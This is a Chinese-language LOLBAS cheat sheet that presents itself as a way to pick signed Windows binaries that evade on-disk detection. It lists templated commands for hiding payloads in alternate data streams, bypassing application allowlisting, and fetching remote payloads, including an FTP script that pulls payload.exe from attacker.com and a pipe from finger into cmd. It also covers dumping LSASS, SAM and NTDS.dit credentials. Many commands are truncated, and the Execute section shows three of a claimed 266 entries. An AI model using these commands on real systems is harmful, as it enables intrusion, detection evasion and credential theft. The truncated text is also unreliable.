# LOLBAS · Windows 白利用速查

> 来源：LOLBAS · GPL-3.0 · 490 条命令 · 生成自 `yml/`
> 用法：按需要的动作找类别（Execute/Download/Compress/Copy/ADS…），挑系统自带的二进制，绕开落地检测。

## ADS（36）

| 二进制 | 命令 | 用途 | 权限 |
|---|---|---|---|
| `Bitsadmin.exe` | `bitsadmin /create 1 bitsadmin /addfile 1 c:\windows\system32\cmd.exe c:\data\playfolder\cmd.exe bitsadmin /SetNotifyCmdLine 1 c:\data\playfolder\1.txt:cmd.exe N` | Performs execution of specified file in the alternate data stream, can be used a | User |
| `Certutil.exe` | `certutil.exe -urlcache -f {REMOTEURL:.ps1} {PATH_ABSOLUTE}:ttt` | Download file from Internet and save it in an NTFS Alternate Data Stream | User |
| `Cmd.exe` | `cmd.exe /c echo regsvr32.exe ^/s ^/u ^/i:{REMOTEURL:.sct} ^scrobj.dll > {PATH}:payload.bat` | Can be used to evade defensive countermeasures or to hide as a persistence mecha | User |
| `Cmd.exe` | `cmd.exe - < {PATH}:payload.bat` | Can be used to evade defensive countermeasures or to hide as a persistence mecha | User |
| `Control.exe` | `control.exe {PATH_ABSOLUTE}:evil.dll` | Can be used to evade defensive countermeasures or to hide as a persistence mecha | User |
| `Cscript.exe` | `cscript //e:vbscript {PATH_ABSOLUTE}:script.vbs` | Can be used to evade defensive countermeasures or to hide as a persistence mecha | User |
| `Diantz.exe` | `diantz.exe {PATH_ABSOLUTE:.exe} {PATH_ABSOLUTE}:targetFile.cab` | Hide data compressed into an Alternate Data Stream. | User |
| `Esentutl.exe` | `esentutl.exe /y {PATH_ABSOLUTE:.exe} /d {PATH_ABSOLUTE}:file.exe /o` | Copy file and hide it in an alternate data stream as a defensive counter measure | User |
| `Esentutl.exe` | `esentutl.exe /y {PATH_ABSOLUTE}:file.exe /d {PATH_ABSOLUTE:.exe} /o` | Extract hidden file within alternate data streams | User |
| `Esentutl.exe` | `esentutl.exe /y {PATH_SMB:.exe} /d {PATH_ABSOLUTE}:file.exe /o` | Copy file and hide it in an alternate data stream as a defensive counter measure | User |
| `Expand.exe` | `expand {PATH_SMB:.bat} {PATH_ABSOLUTE}:file.bat` | Copies files from A to B | User |
| `Extrac32.exe` | `extrac32 {PATH_ABSOLUTE:.cab} {PATH_ABSOLUTE}:file.exe` | Extract data from cab file and hide it in an alternate data stream. | User |
| `Extrac32.exe` | `extrac32 {PATH_ABSOLUTE:.cab} {PATH_ABSOLUTE}:file.exe` | Extract data from cab file and hide it in an alternate data stream. | User |
| `Findstr.exe` | `findstr /V /L W3AllLov3LolBas {PATH_ABSOLUTE:.exe} > {PATH_ABSOLUTE}:file.exe` | Add a file to an alternate data stream to hide from defensive counter measures | User |
| `Findstr.exe` | `findstr /V /L W3AllLov3LolBas {PATH_SMB:.exe} > {PATH_ABSOLUTE}:file.exe` | Add a file to an alternate data stream from a webdav server to hide from defensi | User |
| `Forfiles.exe` | `forfiles /p c:\windows\system32 /m notepad.exe /c "{PATH_ABSOLUTE}:evil.exe"` | Use forfiles to start a new process from a binary hidden in an alternate data st | User |
| `Makecab.exe` | `makecab {PATH_ABSOLUTE:.exe} {PATH_ABSOLUTE}:autoruns.cab` | Hide data compressed into an alternate data stream | User |
| `Makecab.exe` | `makecab {PATH_SMB:.exe} {PATH_ABSOLUTE}:file.cab` | Hide data compressed into an alternate data stream | User |
| `Mavinject.exe` | `Mavinject.exe 4172 /INJECTRUNNING {PATH_ABSOLUTE}:file.dll` | Inject dll file into running process | User |
| `MpCmdRun.exe` | `MpCmdRun.exe -DownloadFile -url {REMOTEURL:.exe} -path {PATH_ABSOLUTE:.exe}:evil.exe` | Hide downloaded data into an Alternate Data Stream | User |
| `Mshta.exe` | `mshta.exe "{PATH_ABSOLUTE}:file.hta"` | Execute code hidden in alternate data stream | User |
| `Print.exe` | `print /D:{PATH_ABSOLUTE}:file.exe {PATH_ABSOLUTE:.exe}` | Hide binary file in alternate data stream to potentially bypass defensive counte | User |
| `PrintBrm.exe` | `PrintBrm -r -f {PATH_ABSOLUTE}:hidden.zip -d {PATH_ABSOLUTE:folder}` | Decompress and extract a ZIP file stored on an alternate data stream to a new fo | User |
| `Reg.exe` | `reg export HKLM\SOFTWARE\Microsoft\Evilreg {PATH_ABSOLUTE}:evilreg.reg` | Hide/plant registry information in Alternate data stream for later use | User |
| `Regedit.exe` | `regedit /E {PATH_ABSOLUTE}:regfile.reg HKEY_CURRENT_USER\MyCustomRegKey` | Hide registry data in alternate data stream | User |
| `Regedit.exe` | `regedit {PATH_ABSOLUTE}:regfile.reg` | Import hidden registry data from alternate data stream | User |
| `Regini.exe` | `regini.exe {PATH}:hidden.ini` | Write to registry | User |
| `Rundll32.exe` | `rundll32 "{PATH}:ADSDLL.dll",DllMain` | Execute code from alternate data stream | User |
| `Sc.exe` | `sc create evilservice binPath="\"c:\\ADS\\file.txt:cmd.exe\" /c echo works > \"c:\ADS\works.txt\"" DisplayName= "evilservice" start= auto\ & sc start evilservic` | Execute binary file hidden inside an alternate data stream | User |
| `Sc.exe` | `sc config {ExistingServiceName} binPath="\"c:\\ADS\\file.txt:cmd.exe\" /c echo works > \"c:\ADS\works.txt\"" & sc start {ExistingServiceName}` | Execute binary file hidden inside an alternate data stream | User |
| `Tar.exe` | `tar -cf {PATH}:ads {PATH_ABSOLUTE:folder}` | Can be used to evade defensive countermeasures, or to hide as part of a persiste | User |
| `Tar.exe` | `tar -xf {PATH}:ads` | Can be used to evade defensive countermeasures, or to hide as part of a persiste | User |
| `Wmic.exe` | `wmic.exe process call create "{PATH_ABSOLUTE}:program.exe"` | Execute binary file hidden in Alternate data streams to evade defensive counter  | User |
| `Wscript.exe` | `wscript //e:vbscript {PATH}:script.vbs` | Execute hidden code to evade defensive counter measures | User |
| `Wscript.exe` | `echo GetObject("script:{REMOTEURL:.js}") > {PATH_ABSOLUTE}:hi.js && wscript.exe {PATH_ABSOLUTE}:hi.js` | Execute hidden code to evade defensive counter measures | User |
| `msxsl.exe` | `msxsl.exe {REMOTEURL:.xml} {REMOTEURL:.xsl} -o {PATH}:ads-name` | Download a file from the internet and save it to an NTFS Alternate Data Stream. | User |

## AWL Bypass（50）

| 二进制 | 命令 | 用途 | 权限 |
|---|---|---|---|
| `Applaunch.exe` | `"C:\Windows\Microsoft.NET\Framework64\v4.0.30319\Applaunch.exe" /activate "{REMOTEURL}#APPLICATION_METADATA_HERE"` | Execute ClickOnce applications in environments where `dfsvc.exe` would normally  | User |
| `Aspnet_Compiler.exe` | `C:\Windows\Microsoft.NET\Framework64\v4.0.30319\aspnet_compiler.exe -v none -p C:\users\cpl.internal\desktop\asptest\ -f C:\users\cpl.internal\desktop\asptest\n` | Execute proxied payload with Microsoft signed binary to bypass application contr | User |
| `Bash.exe` | `bash.exe -c "{CMD}"` | Performs execution of specified file, can be used to bypass Application Whitelis | User |
| `Cmstp.exe` | `cmstp.exe /ni /s {REMOTEURL:.inf}` | Execute code hidden within an inf file. Execute code directly from Internet. | User |
| `Dfsvc.exe` | `rundll32.exe dfshim.dll,ShOpenVerbApplication {REMOTEURL}` | Use binary to bypass Application whitelisting | User |
| `Installutil.exe` | `InstallUtil.exe /logfile= /LogToConsole=false /U {PATH:.dll}` | Use to execute code and bypass application whitelisting | User |
| `Microsoft.Workflow.Compiler.exe` | `Microsoft.Workflow.Compiler.exe {PATH} {PATH:.log}` | Compile and run code | User |
| `Msbuild.exe` | `msbuild.exe {PATH:.xml}` | Compile and run code | User |
| `Msdt.exe` | `msdt.exe -path C:\WINDOWS\diagnostics\index\PCWDiagnostic.xml -af {PATH_ABSOLUTE:.xml} /skip TRUE` | Execute code bypass Application whitelisting | User |
| `Msdt.exe` | `msdt.exe /id PCWDiagnostic /skip force /param "IT_LaunchMethod=ContextMenu IT_BrowseForFile=/../../$(calc).exe"` | Execute code bypass Application allowlisting | User |
| `Regasm.exe` | `regasm.exe {PATH:.dll}` | Execute code and bypass Application whitelisting | Local Admin |
| `Regsvcs.exe` | `regsvcs.exe {PATH:.dll}` | Execute dll file and bypass Application whitelisting | Local Admin |
| `Regsvr32.exe` | `regsvr32 /s /n /u /i:{REMOTEURL:.sct} scrobj.dll` | Execute code from remote scriptlet, bypass Application whitelisting | User |
| `Regsvr32.exe` | `regsvr32.exe /s /u /i:{PATH:.sct} scrobj.dll` | Execute code from scriptlet, bypass Application whitelisting | User |
| `winget.exe` | `winget.exe install --accept-package-agreements -s msstore {name or ID}` | Download and install software from Microsoft Store, even if Microsoft Store App  | User |
| `Advpack.dll` | `rundll32.exe advpack.dll,LaunchINFSection {PATH:.inf},DefaultInstall_SingleUser,1,` | Run local or remote script(let) code through INF file specification. | User |
| `Advpack.dll` | `rundll32.exe advpack.dll,LaunchINFSection {PATH:.inf},,1,` | Run local or remote script(let) code through INF file specification. | User |
| `Dfshim.dll` | `rundll32.exe dfshim.dll,ShOpenVerbApplication {REMOTEURL}` | Use binary to bypass Application whitelisting | User |
| `Ieadvpack.dll` | `rundll32.exe ieadvpack.dll,LaunchINFSection {PATH_ABSOLUTE:.inf},DefaultInstall_SingleUser,1,` | Run local or remote script(let) code through INF file specification. | User |
| `Ieadvpack.dll` | `rundll32.exe ieadvpack.dll,LaunchINFSection {PATH_ABSOLUTE:.inf},,1,` | Run local or remote script(let) code through INF file specification. | User |
| `Setupapi.dll` | `rundll32.exe setupapi.dll,InstallHinfSection DefaultInstall 128 {PATH_ABSOLUTE:.inf}` | Run local or remote script(let) code through INF file specification. | User |
| `Syssetup.dll` | `rundll32 syssetup.dll,SetupInfObjectInstallAction DefaultInstall 128 {PATH_ABSOLUTE:.inf}` | Run local or remote script(let) code through INF file specification (Note May po | User |
| `winrm.vbs` | `%SystemDrive%\BypassDir\cscript //nologo %windir%\System32\winrm.vbs get wmicimv2/Win32_Process?Handle=4 -format:pretty` | Execute arbitrary, unsigned code via XSL script | User |
| `AccCheckConsole.exe` | `AccCheckConsole.exe -window "Untitled - Notepad" {PATH_ABSOLUTE:.dll}` | Local execution of managed code to bypass AppLocker. | User |
| `Bginfo.exe` | `bginfo.exe {PATH:.bgi} /popup /nolicprompt` | Local execution of VBScript | User |
| `Bginfo.exe` | `\\10.10.10.10\webdav\bginfo.exe {PATH:.bgi} /popup /nolicprompt` | Remote execution of VBScript | User |
| `Bginfo.exe` | `\\live.sysinternals.com\Tools\bginfo.exe {PATH_SMB:.bgi} /popup /nolicprompt` | Remote execution of VBScript | User |
| `coregen.exe` | `coregen.exe /L {PATH_ABSOLUTE:.dll} dummy_assembly_name` | Execute DLL code | User |
| `Dotnet.exe` | `dotnet.exe {PATH:.dll}` | Execute code bypassing AWL | User |
| `Dotnet.exe` | `dotnet.exe msbuild {PATH:.csproj}` | Execute code bypassing AWL | User |
| `Fsi.exe` | `fsi.exe {PATH:.fsscript}` | Execute payload with Microsoft signed binary to bypass WDAC policies | User |
| `Fsi.exe` | `fsi.exe` | Execute payload with Microsoft signed binary to bypass WDAC policies | User |
| `FsiAnyCpu.exe` | `fsianycpu.exe {PATH:.fsscript}` | Execute payload with Microsoft signed binary to bypass WDAC policies | User |
| `FsiAnyCpu.exe` | `fsianycpu.exe` | Execute payload with Microsoft signed binary to bypass WDAC policies | User |
| `Msdeploy.exe` | `msdeploy.exe -verb:sync -source:RunCommand -dest:runCommand="{PATH_ABSOLUTE:.bat}"` | Local execution of batch file using msdeploy.exe. | User |
| `msxsl.exe` | `msxsl.exe {PATH:.xml} {PATH:.xsl}` | Local execution of script stored in XSL file. | User |
| `msxsl.exe` | `msxsl.exe {REMOTEURL:.xml} {REMOTEURL:.xml}` | Local execution of remote script stored in XSL script stored as an XML file. | User |
| `rcsi.exe` | `rcsi.exe {PATH:.csx}` | Local execution of arbitrary C# code stored in local CSX file. | User |
| `Remote.exe` | `Remote.exe /s {PATH:.exe} anythinghere` | Executes a process under a trusted Microsoft signed binary | User |
| `Squirrel.exe` | `squirrel.exe --update {REMOTEURL}` | Download and execute binary | User |
| `Squirrel.exe` | `squirrel.exe --updateRollback={REMOTEURL}` | Download and execute binary | User |
| `Tracker.exe` | `Tracker.exe /d {PATH:.dll} /c C:\Windows\write.exe` | Injection of locally stored DLL file into target process. | User |
| `Update.exe` | `Update.exe --update={REMOTEURL}` | Download and execute binary | User |
| `Update.exe` | `Update.exe --update={PATH_SMB:folder}` | Download and execute binary | User |
| `Update.exe` | `Update.exe --updateRollback={REMOTEURL}` | Download and execute binary | User |
| `Update.exe` | `Update.exe --processStart {PATH:.exe} --process-start-args "{CMD:args}"` | Application Whitelisting Bypass | User |
| `Update.exe` | `Update.exe --updateRollback={PATH_SMB:folder}` | Download and execute binary | User |
| `VisualUiaVerifyNative.exe` | `VisualUiaVerifyNative.exe` | Execute proxied payload with Microsoft signed binary to bypass WDAC policies | User |
| `Wfc.exe` | `wfc.exe {PATH_ABSOLUTE:.xoml}` | Execute proxied payload with Microsoft signed binary to bypass WDAC policies | User |
| `vstest.console.exe` | `vstest.console.exe {PATH:.dll}` | Proxy Execution and AWL bypass, Adversaries may run malicious code embedded insi | User |

## Compile（8）

| 二进制 | 命令 | 用途 | 权限 |
|---|---|---|---|
| `Csc.exe` | `csc.exe -out:{PATH:.exe} {PATH:.cs}` | Compile attacker code on system. Bypass defensive counter measures. | User |
| `Csc.exe` | `csc -target:library {PATH:.cs}` | Compile attacker code on system. Bypass defensive counter measures. | User |
| `Ilasm.exe` | `ilasm.exe {PATH_ABSOLUTE:.txt} /exe` | Compile attacker code on system. Bypass defensive counter measures. | User |
| `Ilasm.exe` | `ilasm.exe {PATH_ABSOLUTE:.txt} /dll` | A description of the usecase | User |
| `Jsc.exe` | `jsc.exe {PATH:.js}` | Compile attacker code on system. Bypass defensive counter measures. | User |
| `Jsc.exe` | `jsc.exe /t:library {PATH:.js}` | Compile attacker code on system. Bypass defensive counter measures. | User |
| `vbc.exe` | `vbc.exe /target:exe {PATH_ABSOLUTE:.vb}` | Compile attacker code on system. Bypass defensive counter measures. | User |
| `vbc.exe` | `vbc -reference:Microsoft.VisualBasic.dll {PATH_ABSOLUTE:.vb}` | Compile attacker code on system. Bypass defensive counter measures. | User |

## Conceal（1）

| 二进制 | 命令 | 用途 | 权限 |
|---|---|---|---|
| `DeviceCredentialDeployment.exe` | `DeviceCredentialDeployment` | Can be used to stealthily run a console application (e.g. cmd.exe) in the backgr | User |

## Copy（13）

| 二进制 | 命令 | 用途 | 权限 |
|---|---|---|---|
| `Bitsadmin.exe` | `bitsadmin /create 1 & bitsadmin /addfile 1 c:\windows\system32\cmd.exe c:\data\playfolder\cmd.exe & bitsadmin /RESUME 1 & bitsadmin /Complete 1 & bitsadmin /res` | Copy file | User |
| `Colorcpl.exe` | `colorcpl {PATH}` | Copies file(s) to a subfolder of a generally trusted folder (c:\Windows\System32 | User |
| `Esentutl.exe` | `esentutl.exe /y {PATH_ABSOLUTE:.source.vbs} /d {PATH_ABSOLUTE:.dest.vbs} /o` | Copies files from A to B | User |
| `Esentutl.exe` | `esentutl.exe /y /vss c:\windows\ntds\ntds.dit /d {PATH_ABSOLUTE:.dit}` | Copy/extract a locked file such as the AD Database | Admin |
| `Expand.exe` | `expand {PATH_ABSOLUTE:.source.ext} {PATH_ABSOLUTE:.dest.ext}` | Copies files from A to B | User |
| `Extrac32.exe` | `extrac32.exe /C {PATH_ABSOLUTE:.source.exe} {PATH_ABSOLUTE:.dest.exe}` | Copy file | User |
| `Print.exe` | `print /D:{PATH_ABSOLUTE:.dest.exe} {PATH_ABSOLUTE:.source.exe}` | Copy files | User |
| `Print.exe` | `print /D:{PATH_ABSOLUTE:.dest.exe} {PATH_SMB:.source.exe}` | Copy/Download file from remote server | User |
| `Replace.exe` | `replace.exe {PATH_ABSOLUTE:.cab} {PATH_ABSOLUTE:folder} /A` | Copy files | User |
| `Tar.exe` | `tar -xf {PATH_SMB:.tar}` | Copy files | User |
| `Wmic.exe` | `wmic.exe datafile where "Name='C:\\windows\\system32\\calc.exe'" call Copy "C:\\users\\public\\calc.exe"` | Copy file. | User |
| `dtutil.exe` | `dtutil.exe /FILE {PATH_ABSOLUTE:.source.ext} /COPY FILE;{PATH_ABSOLUTE:.dest.ext}` | Use to copies the source file to the destination file | Administrator |
| `Msdeploy.exe` | `msdeploy.exe -verb:sync -source:filePath={PATH_ABSOLUTE:.source.ext} -dest:filePath={PATH_ABSOLUTE:.dest.ext}` | Copy file. | User |

## Credentials（5）

| 二进制 | 命令 | 用途 | 权限 |
|---|---|---|---|
| `Cmdkey.exe` | `cmdkey /list` | Get credential information from host | User |
| `Findstr.exe` | `findstr /S /I cpassword \\sysvol\policies\*.xml` | Find credentials stored in cpassword attrbute | User |
| `Reg.exe` | `reg save HKLM\SECURITY {PATH_ABSOLUTE:.1.bak} && reg save HKLM\SYSTEM {PATH_ABSOLUTE:.2.bak} && reg save HKLM\SAM {PATH_ABSOLUTE:.3.bak}` | Dump credentials from the Security Account Manager (SAM) | Administrator |
| `Rpcping.exe` | `rpcping -s 127.0.0.1 -e 1234 -a privacy -u NTLM` | Capture credentials on a non-standard port | User |
| `Rpcping.exe` | `rpcping /s 10.0.0.35 /e 9997 /a connect /u NTLM` | Relay a NTLM authentication over RPC (ncacn_ip_tcp) on a custom port | User |

## Decode（2）

| 二进制 | 命令 | 用途 | 权限 |
|---|---|---|---|
| `Certutil.exe` | `certutil -decode {PATH:.base64} {PATH}` | Decode files to evade defensive measures | User |
| `Certutil.exe` | `certutil -decodehex {PATH:.hex} {PATH}` | Decode files to evade defensive measures | User |

## Download（62）

| 二进制 | 命令 | 用途 | 权限 |
|---|---|---|---|
| `GfxDownloadWrapper.exe` | `C:\Windows\System32\DriverStore\FileRepository\igdlh64.inf_amd64_[0-9]+\GfxDownloadWrapper.exe "URL" "DESTINATION FILE"` | Download file from internet | User |
| `AppInstaller.exe` | `start ms-appinstaller://?source={REMOTEURL:.exe}` | Download file from Internet | User |
| `Bitsadmin.exe` | `bitsadmin /create 1 bitsadmin /addfile 1 https://live.sysinternals.com/autoruns.exe c:\data\playfolder\autoruns.exe bitsadmin /RESUME 1 bitsadmin /complete 1` | Download file from Internet | User |
| `CertOC.exe` | `certoc.exe -GetCACAPS {REMOTEURL:.ps1}` | Download scripts, webshells etc. | User |
| `CertReq.exe` | `CertReq -Post -config {REMOTEURL} {PATH_ABSOLUTE} {PATH:.txt}` | Download file from Internet | User |
| `Certutil.exe` | `certutil.exe -urlcache -f {REMOTEURL:.exe} {PATH:.exe}` | Download file from Internet | User |
| `Certutil.exe` | `certutil.exe -verifyctl -f {REMOTEURL:.exe} {PATH:.exe}` | Download file from Internet | User |
| `Certutil.exe` | `certutil.exe -URL {REMOTEURL:.exe}` | Download file from Internet | User |
| `Cmd.exe` | `type {PATH_SMB} > {PATH_ABSOLUTE}` | Download/copy a file from a WebDAV server | User |
| `cmdl32.exe` | `cmdl32 /vpn /lan %cd%\config` | Download file from Internet | User |
| `ConfigSecurityPolicy.exe` | `ConfigSecurityPolicy.exe {REMOTEURL}` | Downloads payload from remote server | User |
| `Desktopimgdownldr.exe` | `set "SYSTEMROOT=C:\Windows\Temp" && cmd /c desktopimgdownldr.exe /lockscreenurl:{REMOTEURL} /eventName:desktopimgdownldr` | Download arbitrary files from a web server | User |
| `Diantz.exe` | `diantz.exe {PATH_SMB:.exe} {PATH_ABSOLUTE:.cab}` | Download and compress into a cab file. | User |
| `Esentutl.exe` | `esentutl.exe /y {PATH_SMB:.source.exe} /d {PATH_SMB:.dest.exe} /o` | Use to copy files from one unc path to another | User |
| `Expand.exe` | `expand {PATH_SMB:.bat} {PATH_ABSOLUTE:.bat}` | Use to copies the source file to the destination file | User |
| `Extrac32.exe` | `extrac32 /Y /C {PATH_SMB} {PATH_ABSOLUTE}` | Download file from UNC/WEBDav | User |
| `Findstr.exe` | `findstr /V /L W3AllLov3LolBas {PATH_SMB:.exe} > {PATH_ABSOLUTE:.exe}` | Download/Copy file from webdav server | User |
| `Finger.exe` | `finger user@example.host.com \| more +2 \| cmd` | Download malicious payload | User |
| `Ftp.exe` | `cmd.exe /c "@echo open attacker.com 21>ftp.txt&@echo USER attacker>>ftp.txt&@echo PASS PaSsWoRd>>ftp.txt&@echo binary>>ftp.txt&@echo GET /payload.exe>>ftp.txt&@` | Spawn new process using ftp.exe. Ftp.exe downloads the binary. | User |
| `Hh.exe` | `HH.exe {REMOTEURL:.bat}` | Download files from url | User |
| `IMEWDBLD.exe` | `C:\Windows\System32\IME\SHARED\IMEWDBLD.exe {REMOTEURL}` | Download file from Internet | User |
| `Ieexec.exe` | `ieexec.exe {REMOTEURL:.exe}` | Download and run attacker code from remote location | User |
| `Installutil.exe` | `InstallUtil.exe {REMOTEURL}` | Downloads payload from remote server | User |
| `Ldifde.exe` | `Ldifde -i -f {PATH:.ldf}` | Download file from Internet | Administrator |
| `Makecab.exe` | `makecab {PATH_SMB:.exe} {PATH_ABSOLUTE:.cab}` | Download file and compress into a cab file | User |
| `Mmc.exe` | `mmc.exe -Embedding {PATH_ABSOLUTE:.msc}` | Download file from Internet | User |
| `MpCmdRun.exe` | `MpCmdRun.exe -DownloadFile -url {REMOTEURL:.exe} -path {PATH_ABSOLUTE:.exe}` | Download file | User |
| `MpCmdRun.exe` | `copy "C:\ProgramData\Microsoft\Windows Defender\Platform\4.18.2008.9-0\MpCmdRun.exe" C:\Users\Public\Downloads\MP.exe && chdir "C:\ProgramData\Microsoft\Windows` | Download file | User |
| `Msedge.exe` | `msedge.exe {REMOTEURL:.exe.txt}` | Download file from the internet | User |
| `Msedge.exe` | `msedge.exe --headless --enable-logging --disable-gpu --dump-dom "{REMOTEURL:.base64.html}" > {PATH:.b64}` | Download file from the internet | User |
| `Mshta.exe` | `mshta.exe {REMOTEURL}` | Downloads payload from remote server | User |
| `msoxmled.exe` | `msoxmled.exe /verb open {REMOTEURL}` | It will download a remote payload and place it in INetCache. | User |
| `Ngen.exe` | `ngen.exe {REMOTEURL}` | It will download a remote payload and place it in INetCache. | User |
| `OneDriveStandaloneUpdater.exe` | `OneDriveStandaloneUpdater` | Download a file from the Internet without executing any anomalous executables wi | User |
| `Presentationhost.exe` | `Presentationhost.exe {REMOTEURL}` | Downloads payload from remote server | User |
| `PrintBrm.exe` | `PrintBrm -b -d {PATH_SMB:folder} -f {PATH_ABSOLUTE:.zip}` | Exfiltrate the contents of a remote folder on a UNC share into a zip file | User |
| `Replace.exe` | `replace.exe {PATH_SMB:.exe} {PATH_ABSOLUTE:folder} /A` | Download file | User |
| `winget.exe` | `winget.exe install --accept-package-agreements -s msstore {name or ID}` | Download and install software from Microsoft Store, even if Microsoft Store App  | User |
| `Xwizard.exe` | `xwizard RunWizard {7940acf8-60ba-4213-a7c3-f3b400ee266d} /z{REMOTEURL}` | Download file from Internet | User |
| `msedge_proxy.exe` | `C:\Program Files (x86)\Microsoft\Edge\Application\msedge_proxy.exe {REMOTEURL:.zip}` | Download file from the internet | User |
| `PhotoViewer.dll` | `rundll32.exe "C:\Program Files\Windows Photo Viewer\PhotoViewer.dll",ImageView_Fullscreen {REMOTEURL}` | Download file from remote location. | User |
| `Scrobj.dll` | `rundll32.exe C:\Windows\System32\scrobj.dll,GenerateTypeLib {REMOTEURL:.exe}` | Download file from remote location. | User |
| `Shimgvw.dll` | `rundll32.exe c:\Windows\System32\shimgvw.dll,ImageView_Fullscreen {REMOTEURL:.exe}` | Download file from remote location. | User |
| `Bcp.exe` | `bcp "SELECT payload_data FROM database.dbo.payloads WHERE id=1" queryout "C:\Windows\Temp\payload.exe" -S localhost -T -c` | Extract malicious executable from database storage to local file system for exec | User |
| `ECMangen.exe` | `ECMangen.exe {REMOTEURL}` | It will download a remote payload and place it in INetCache | User |
| `Excel.exe` | `Excel.exe {REMOTEURL}` | It will download a remote payload and place it in INetCache. | User |
| `MSAccess.exe` | `MSAccess.exe {REMOTEURL}` | It will download a remote payload (if it has the filename extension .mdb) and pl | User |
| `MsoHtmEd.exe` | `MsoHtmEd.exe {REMOTEURL}` | It will download a remote payload and place it in INetCache. | User |
| `Mspub.exe` | `mspub.exe {REMOTEURL}` | It will download a remote payload and place it in INetCache. | User |
| `msxsl.exe` | `msxsl.exe {REMOTEURL:.xml} {REMOTEURL:.xsl} -o {PATH}` | Download a file from the internet and save it to disk. | User |
| `Outlook.exe` | `Outlook.exe {REMOTEURL}` | It will download a remote payload and place it in INetCache. | User |
| `Powerpnt.exe` | `Powerpnt.exe {REMOTEURL}` | It will download a remote payload and place it in INetCache. | User |
| `ProtocolHandler.exe` | `ProtocolHandler.exe {REMOTEURL}` | It will open the specified URL in the default web browser, which (if the URL poi | User |
| `Squirrel.exe` | `squirrel.exe --download {REMOTEURL}` | Download binary | User |
| `Update.exe` | `Update.exe --download {REMOTEURL}` | Download binary | User |
| `Visio.exe` | `Visio.exe {REMOTEURL}` | It will download a remote payload and place it in INetCache. | User |
| `VSLaunchBrowser.exe` | `VSLaunchBrowser.exe .exe {REMOTEURL:.exe}` | It will download a remote file to INetCache and open it using the default app as | User |
| `WinProj.exe` | `WinProj.exe {REMOTEURL}` | It will download a remote payload and place it in INetCache. | User |
| `Winword.exe` | `winword.exe {REMOTEURL}` | It will download a remote payload and place it in INetCache. | User |
| `Wsl.exe` | `wsl.exe --exec bash -c 'cat < /dev/tcp/192.168.1.10/54 > binary'` | Download file | User |
| `devtunnel.exe` | `devtunnel.exe host -p 8080` | Download Files, Upload Files, Data Exfiltration | User |
| `xsd.exe` | `xsd.exe {REMOTEURL}` | It will download a remote payload and place it in INetCache | User |

## Dump（21）

| 二进制 | 命令 | 用途 | 权限 |
|---|---|---|---|
| `Diskshadow.exe` | `diskshadow.exe /s {PATH:.txt}` | Use diskshadow to exfiltrate data from VSS such as NTDS.dit | User |
| `rdrleakdiag.exe` | `rdrleakdiag.exe /p 940 /o {PATH_ABSOLUTE:folder} /fullmemdmp /wait 1` | Dump process by PID. | User |
| `rdrleakdiag.exe` | `rdrleakdiag.exe /p 832 /o {PATH_ABSOLUTE:folder} /fullmemdmp /wait 1` | Dump LSASS process. | Administrator |
| `rdrleakdiag.exe` | `rdrleakdiag.exe /p 832 /o {PATH_ABSOLUTE:folder} /fullmemdmp /snap` | Dump LSASS process mutliple times. | Administrator |
| `Tttracer.exe` | `TTTracer.exe -dumpFull -attach {PID}` | Dump process by PID | Administrator |
| `wbadmin.exe` | `wbadmin start backup -backupTarget:{PATH_ABSOLUTE:folder} -include:C:\Windows\NTDS\NTDS.dit,C:\Windows\System32\config\SYSTEM -quiet` | Snapshoting of Active Directory NTDS.dit database | Administrator, Backup Operators, SeBackupPrivilege |
| `wbadmin.exe` | `wbadmin start recovery -version:<VERSIONIDENTIFIER> -recoverytarget:{PATH_ABSOLUTE:folder} -itemtype:file -items:C:\Windows\NTDS\NTDS.dit,C:\Windows\System32\co` | Dumping of Active Directory NTDS.dit database | Administrator, Backup Operators, SeBackupPrivilege |
| `Comsvcs.dll` | `rundll32 C:\windows\system32\comsvcs.dll MiniDump {LSASS_PID} dump.bin full` | Dump Lsass.exe process memory to retrieve credentials. | SYSTEM |
| `adplus.exe` | `adplus.exe -hang -pn lsass.exe -o {PATH_ABSOLUTE:folder} -quiet` | Create memory dump and parse it offline | SYSTEM |
| `adplus.exe` | `adplus.exe -c {PATH:.xml}` | Run commands under a trusted Microsoft signed binary | SYSTEM |
| `Createdump.exe` | `createdump.exe -n -f {PATH:.dmp} {PID}` | Dump process memory contents using PID. | SYSTEM |
| `dsdbutil.exe` | `dsdbutil.exe "activate instance ntds" "snapshot" "create" "quit" "quit"` | Snapshoting of Active Directory NTDS.dit database | Administrator |
| `dsdbutil.exe` | `dsdbutil.exe "activate instance ntds" "snapshot" "mount {GUID}" "quit" "quit"` | Mounting the snapshot to access the ntds.dit with `copy c:\<Snap Volume>\windows | Administrator |
| `dsdbutil.exe` | `dsdbutil.exe "activate instance ntds" "snapshot" "delete {GUID}" "quit" "quit"` | Deletes the snapshot | Administrator |
| `dsdbutil.exe` | `dsdbutil.exe "activate instance ntds" "snapshot" "create" "list all" "mount 1" "quit" "quit"` | Mounting the snapshot identifier 1 and accessing it with `copy c:\<Snap Volume>\ | Administrator |
| `dsdbutil.exe` | `dsdbutil.exe "activate instance ntds" "snapshot" "list all" "delete 1" "quit" "quit"` | deletes the snapshot | Administrator |
| `Dump64.exe` | `dump64.exe {PID} out.dmp` | Create memory dump and parse it offline to retrieve credentials. | Administrator |
| `DumpMinitool.exe` | `DumpMinitool.exe --file {PATH_ABSOLUTE} --processId 1132 --dumpType Full` | Create memory dump and parse it offline | Administrator |
| `ntdsutil.exe` | `ntdsutil.exe "ac i ntds" "ifm" "create full c:\" q q` | Dumping of Active Directory NTDS.dit database | Administrator |
| `Sqldumper.exe` | `sqldumper.exe 464 0 0x0110` | Dump process using PID. | Administrator |
| `Sqldumper.exe` | `sqldumper.exe 540 0 0x01100:40` | Dump LSASS.exe to Mimikatz compatible dump using PID. | Administrator |

## Encode（1）

| 二进制 | 命令 | 用途 | 权限 |
|---|---|---|---|
| `Certutil.exe` | `certutil -encode {PATH} {PATH:.base64}` | Encode files to evade defensive measures | User |

## Execute（266）

| 二进制 | 命令 | 用途 | 权限 |
|---|---|---|---|
| `code.exe` | `code.exe tunnel --accept-server-license-terms --name "tunnel-name"` | Reverse PowerShell session over MS provided infrastructure. | User |
| `Powershell.exe` | `powershell.exe -ep bypass -file c:\path\to\a\script.ps1` | Execute PowerShell cmdlets, .NET code, and just about anything else your heart d | User |
| `Powershell.exe` | `powershell.exe -ep bypass -command "Invoke-AllTheThings..."` | Execute PowerShell cmdlets, .NET code, and just about anything else your heart d | User |
